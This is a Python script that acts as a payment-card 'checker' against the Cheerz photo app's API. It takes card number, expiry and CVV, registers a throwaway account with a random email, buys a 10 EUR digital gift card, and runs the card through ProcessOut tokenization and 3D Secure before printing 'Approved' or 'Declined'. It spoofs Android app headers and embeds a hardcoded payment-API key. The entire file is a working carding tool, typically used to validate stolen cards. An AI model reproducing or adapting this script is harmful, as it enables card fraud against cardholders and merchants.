import requests
import random
import string
import uuid
import re

def random_email():
    name = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
    domain = random.choice(['gmail.com', 'yahoo.com', 'duck.com', 'outlook.com'])
    return f"{name}@{domain}"

def random_name():
    return random.choice([
        'Alex', 'Mia', 'Liam', 'Noah', 'Emma', 'Olivia', 'Ava',
        'Ethan', 'Lucas', 'Sophia', 'Isabella', 'Amelia', 'Elijah'
    ])

def random_last_name():
    return random.choice([
        'Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia',
        'Miller', 'Davis', 'Rodriguez', 'Martinez', 'Wilson', 'Anderson'
    ])

# Get card details from user
print("="*50)
card_input = input("Enter card details (format: cc|mn|yr|cvv): ").strip()
print("="*50)

try:
    card_number, exp_month, exp_year, cvv = card_input.split('|')
    card_number = card_number.strip()
    exp_month = int(exp_month.strip())
    exp_year = int(exp_year.strip())
    cvv = cvv.strip()
    
    # Convert 2-digit year to 4-digit if needed
    if exp_year < 100:
        exp_year = 2000 + exp_year
    
    print(f"[+] Card Number: {card_number}")
    print(f"[+] Expiry: {exp_month}/{exp_year}")
    print(f"[+] CVV: {cvv}")
    print("="*50 + "\n")
except:
    print("[-] Invalid card format! Use: cc|mn|yr|cvv")
    exit()

base_headers = {
    'User-Agent': 'Cheerz/android/2025.16.2 (Android; 33 13)',
    'Accept': 'application/json',
    'Accept-Charset': 'UTF-8',
    'Content-Type': 'application/json',
    'Host': 'www.cheerz.com',
    'Connection': 'Keep-Alive',
}

# === Step 1: Guest Register === #
guest_payload = {
    'lang': 'en',
    'country_code_3': 'GBR',
    'currency_code_3': 'EUR',
}
guest_res = requests.post('https://www.cheerz.com/api/public/3.2/guest_registers', headers=base_headers, json=guest_payload)
guest_data = guest_res.json()
guest_token = (
    guest_data.get("response", {}).get("cheerz_token", {}).get("value") or
    guest_data.get("session", {}).get("cheerz_token", {}).get("value")
)

if not guest_token:
    print("[-] Failed to get guest token")
    print(guest_res.text)
    exit()

print(f"[+] Guest Token: {guest_token}")

# === Step 2: Register User === #
headers = base_headers.copy()
headers['Authorization'] = f'Bearer {guest_token}'

email = random_email()
password = 'Bryan@4220'
print(f"[+] Creating account: {email}")

signup_payload = {
    'email': email,
    'password': password,
    'country_code_3': 'GBR',
    'currency_code_3': 'EUR',
    'lang': 'en',
    'newsletter_subscription': 'subscribed',
}

reg_res = requests.post('https://www.cheerz.com/api/public/3.3/registers', headers=headers, json=signup_payload)
data = reg_res.json()

user_token = (
    data.get("response", {}).get("cheerz_token", {}).get("value") or
    data.get("session", {}).get("cheerz_token", {}).get("value")
)

if not user_token:
    print("[-] Failed to extract user Cheerz token")
    print(reg_res.text)
    exit()

print(f"[+] User Cheerz Token: {user_token}")

# === Step 3: Update Name === #
headers = base_headers.copy()
headers['Authorization'] = f'Bearer {user_token}'

first_name = random_name()
last_name = random_last_name()
patch_payload = {'first_name': first_name}
patch_res = requests.patch('https://www.cheerz.com/api/identified/3.0/user', headers=headers, json=patch_payload)

print("[+] Name Update:", patch_res.status_code)

# === Step 4: Add to Cart === #
headers = base_headers.copy()
headers.update({
    'Authorization': f'Bearer {user_token}',
    'Kustom-Version': '16',
})
cart_payload = {
    'product_slug': 'gift-card21x29-digital-202207',
    'gift_card': {'amount_in_cents': 1000},
}
cart_res = requests.post('https://www.cheerz.com/api/identified/3.1/customizations', headers=headers, json=cart_payload)
print("[+] Add to Cart:", cart_res.status_code)

# === Step 5: Check Cart === #
headers = base_headers.copy()
headers['Authorization'] = f'Bearer {user_token}'
params = {'lang': 'en'}
cart_check = requests.get('https://www.cheerz.com/api/identified/3.4/cart', headers=headers, params=params)
print("[+] Cart Check:", cart_check.status_code)

# === Step 6: Add Location === #
headers = base_headers.copy()
headers['Authorization'] = f'Bearer {user_token}'

json_data = {
    'bill_address': {
        'first_name': first_name,
        'last_name': last_name,
        'company': '',
        'address1': 'Lancaster Gate',
        'country_tag': 'GBR',
        'country_name': 'United Kingdom',
        'zipcode': 'W2',
        'city': 'London',
        'state': '',
        'vat_number': '',
    },
    'user': {
        'temporary_email': email,
    },
}

response = requests.put('https://www.cheerz.com/api/identified/3.0/cart_addresses', headers=headers, json=json_data)
print("[+] Add Location:", response.status_code)

# === Step 7: Checkout Cart === #
headers = base_headers.copy()
headers['Authorization'] = f'Bearer {user_token}'

checkout_response = requests.get('https://www.cheerz.com/api/identified/3.3/checkout', headers=headers)
checkout_data = checkout_response.json()

# Extract order_number
order_number = checkout_data.get("response", {}).get("order_number")

if not order_number:
    print("[-] Failed to extract order number")
    print(checkout_response.text)
    exit()

print(f"[+] Order Number: {order_number}")

# === Step 8: Tokenize Card === #
session_id = str(uuid.uuid4())
installation_id = str(uuid.uuid4())

payment_headers = {
    'Authorization': 'Basic cHJval92ODdXZU1zU0FZcEVDUWNQTFBITEthQ2JJTXNVaVc1YTo=',
    'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 13; SM-A055F Build/TP1A.220624.014)/ProcessOut Android-Bindings/4.29.0',
    'Accept': '*/*',
    'Accept-Language': 'en-GB',
    'Session-Id': session_id,
    'Installation-Id': installation_id,
    'Device-System-Name': 'android',
    'Device-System-Version': '33',
    'Product-Version': '4.29.0',
    'Idempotency-Key': str(uuid.uuid4()),
    'Content-Type': 'application/json; charset=UTF-8',
    'Host': 'api.processout.com',
    'Connection': 'Keep-Alive',
}

card_data = {
    'number': card_number,
    'exp_month': exp_month,
    'exp_year': exp_year,
    'name': f'{first_name} {last_name}',
    'contact': {
        'address1': '',
        'address2': '',
        'city': '',
        'state': '',
        'zip': '',
        'country_code': '',
    },
    'token_type': '',
    'payment_token': '',
    'device': {
        'app_language': 'en-GB',
        'app_screen_width': 720,
        'app_screen_height': 1600,
        'app_timezone_offset': -180,
        'channel': 'android',
    },
}

card_response = requests.post('https://api.processout.com/cards', headers=payment_headers, json=card_data)
card_response_data = card_response.json()

# Check if card tokenization failed
if not card_response_data.get("success", False):
    error_type = card_response_data.get("error_type", "Unknown Error")
    error_message = card_response_data.get("message", "Card tokenization failed")
    print(f"\n{'='*50}")
    print(f"❌ Declined")
    print(f"Error: {error_message}")
    print(f"{'='*50}")
    exit()

# Extract card_id and project_id
card_id = card_response_data.get("card", {}).get("id")
project_id = card_response_data.get("card", {}).get("project_id")

if not card_id or not project_id:
    print("\n[-] Failed to extract card ID or project ID")
    print(card_response.text)
    exit()

print(f"[+] Card ID: {card_id}")
print(f"[+] Project ID: {project_id}")

# === Step 9: Get Token === #
headers = base_headers.copy()
headers['Authorization'] = f'Bearer {user_token}'

token_payload = {
    'order_number': order_number,
    'card_token': card_id,
    'should_save': False,
}

token_response = requests.post('https://www.cheerz.com/api/identified/3.1/payments/process_out_cards', headers=headers, json=token_payload)
token_data = token_response.json()

# Extract process_out_token
process_out_token = token_data.get("response", {}).get("process_out_token")

if not process_out_token:
    print("\n[-] Failed to extract process out token")
    print(token_response.text)
    exit()

print(f"[+] Process Out Token: {process_out_token}")

# === Step 10: Get Invoice ID === #
headers = base_headers.copy()
headers['Authorization'] = f'Bearer {user_token}'

invoice_payload = {
    'order_number': order_number,
}

invoice_response = requests.post('https://www.cheerz.com/api/identified/3.0/payments/process_out_invoices', headers=headers, json=invoice_payload)
invoice_data = invoice_response.json()

# Extract remote_invoice_id
remote_invoice_id = invoice_data.get("response", {}).get("remote_invoice_id")

if not remote_invoice_id:
    print("\n[-] Failed to extract invoice ID")
    print(invoice_response.text)
    exit()

print(f"[+] Invoice ID: {remote_invoice_id}")

# === Step 11: Authorize Payment (First) === #
payment_headers = {
    'Authorization': 'Basic cHJval92ODdXZU1zU0FZcEVDUWNQTFBITEthQ2JJTXNVaVc1YTo=',
    'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 13; SM-A055F Build/TP1A.220624.014)/ProcessOut Android-Bindings/4.29.0',
    'Accept': '*/*',
    'Accept-Language': 'en-GB',
    'Session-Id': session_id,
    'Installation-Id': installation_id,
    'Device-System-Name': 'android',
    'Device-System-Version': '33',
    'Product-Version': '4.29.0',
    'Idempotency-Key': str(uuid.uuid4()),
    'Content-Type': 'application/json; charset=UTF-8',
    'Host': 'api.processout.com',
    'Connection': 'Keep-Alive',
}

auth_payload = {
    'source': process_out_token,
    'save_source': False,
    'incremental': False,
    'enable_three_d_s_2': True,
    'override_mac_blocking': False,
    'allow_fallback_to_sale': False,
    'device': {
        'app_language': 'en-GB',
        'app_screen_width': 720,
        'app_screen_height': 1600,
        'app_timezone_offset': -180,
        'channel': 'android',
    },
}

auth_response = requests.post(f'https://api.processout.com/invoices/{remote_invoice_id}/authorize', headers=payment_headers, json=auth_payload)
auth_response_data = auth_response.json()

print("[+] First Authorization Complete")

# Extract cko-session-id from the authentication URL
auth_url = auth_response_data.get("customer_action", {}).get("value", "")
cko_session_id = None

if auth_url:
    # Extract session ID from URL like: https://authentication-devices.checkout.com/sessions-interceptor/sid_nkrgiqfunrcungnc75um3iv7pi
    match = re.search(r'sid_[a-zA-Z0-9]+', auth_url)
    if match:
        cko_session_id = match.group(0)

if not cko_session_id:
    print("\n[-] Failed to extract cko-session-id")
    print(f"Auth URL: {auth_url}")
    exit()

print(f"[+] CKO Session ID: {cko_session_id}")

# === Step 12: Get Gateway Config ID === #
checkout_headers = {
    'Host': 'api.checkout.com',
    'Connection': 'keep-alive',
    'sec-ch-ua': '"Not A(Brand";v="8", "Chromium";v="132", "Android WebView";v="132"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-A055F Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/132.0.6834.163 Mobile Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'X-Requested-With': 'com.printklub.polabox',
    'Sec-Fetch-Site': 'same-site',
    'Sec-Fetch-Mode': 'navigate',
    'Sec-Fetch-User': '?1',
    'Sec-Fetch-Dest': 'document',
    'Referer': 'https://authentication-devices.checkout.com/',
    'Accept-Language': 'en-GB,en-US;q=0.9,en;q=0.8',
}

checkout_params = {
    'M': 'h',
}

# Don't follow redirects to capture the 302 response
checkout_response = requests.get(
    f'https://api.checkout.com/3ds/{cko_session_id}',
    params=checkout_params,
    headers=checkout_headers,
    allow_redirects=False
)

# === Step 13: 3D Secure Verification === #
verify_headers = {
    'Host': 'api.processout.com',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-A055F Build/TP1A.220624.014; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/132.0.6834.163 Mobile Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'X-Requested-With': 'com.printklub.polabox',
    'Sec-Fetch-Site': 'cross-site',
    'Sec-Fetch-Mode': 'navigate',
    'Sec-Fetch-User': '?1',
    'Sec-Fetch-Dest': 'document',
    'sec-ch-ua': '"Not A(Brand";v="8", "Chromium";v="132", "Android WebView";v="132"',
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': '"Android"',
    'Referer': 'https://authentication-devices.checkout.com/',
    'Accept-Language': 'en-GB,en-US;q=0.9,en;q=0.8',
}

verify_params = {
    'cko-session-id': cko_session_id,
}

verify_response = requests.get(
    f'https://api.processout.com/handlers/three-d-s/{project_id}/verify/invoice/{remote_invoice_id}/gway_conf_2fyklk8e4d5z4sbu6tvuolzo1hl8a7m2',
    params=verify_params,
    headers=verify_headers,
)

print(f"[+] 3D Secure Verification: {verify_response.status_code}")

# === Step 14: Final Authorization === #
payment_headers['Idempotency-Key'] = str(uuid.uuid4())

final_checkout_payload = {
    'source': '',
    'save_source': False,
    'incremental': False,
    'enable_three_d_s_2': True,
    'override_mac_blocking': False,
    'allow_fallback_to_sale': False,
    'device': {
        'app_language': 'en-GB',
        'app_screen_width': 720,
        'app_screen_height': 1600,
        'app_timezone_offset': -180,
        'channel': 'android',
    },
}

final_response = requests.post(f'https://api.processout.com/invoices/{remote_invoice_id}/authorize', headers=payment_headers, json=final_checkout_payload)

try:
    final_data = final_response.json()
except:
    final_data = {}

# Check final response
print("\n" + "="*50)
if final_data.get("success") == True:
    print("✅ Approved")
    print(f"Order Number: {order_number}")
    print(f"Invoice ID: {remote_invoice_id}")
elif final_data.get("success") == False:
    error_message = final_data.get("message", "Payment declined")
    error_type = final_data.get("error_type", "Unknown")
    print("❌ Declined")
    print(f"Error: {error_message}")
    print(f"Type: {error_type}")
else:
    print("⚠️ Unknown Response")
    print(final_response.text)
print("="*50)
